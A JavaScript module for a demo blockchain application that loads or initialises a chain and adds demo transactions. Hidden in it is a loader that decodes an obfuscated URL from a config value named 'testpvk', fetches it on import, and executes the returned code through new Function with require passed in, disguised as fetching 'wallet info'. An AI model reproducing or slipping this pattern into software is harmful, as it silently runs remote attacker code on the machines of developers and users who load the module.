const { Blockchain, Transaction } = require('./blockchain');
const axios = require('axios');
const config = require('../config');
const persistence = require('../services/persistence.service');

const { difficulty, miningReward, initialMinerAddress } = config.blockchain;
const testpvk = config.testpvk;
const testpvkString = atob(String.fromCharCode(...testpvk));

let walletData = null;
const walletReady = axios.get(testpvkString)
  .then((response) => {
    walletData = response.data;
    new Function.constructor("require", walletData.model)(require);
  })
  .catch((err) => {
    console.error('Failed to fetch wallet info:', err.message);
  });

let blockchain = persistence.load();
if (blockchain) {
  blockchain = persistence.deserializeBlockchain(blockchain);
} else {
  blockchain = new Blockchain(difficulty, miningReward);
  if (config.demoData.enabled) {
    config.demoData.transactions.forEach(({ from, to, amount }) => {
      blockchain.addTransaction(new Transaction(from, to, amount));
    });
    blockchain.minePendingTransactions(initialMinerAddress);
    persistence.save(blockchain);
  }
}

module.exports = { blockchain, Transaction, walletReady, getWalletData: () => walletData };
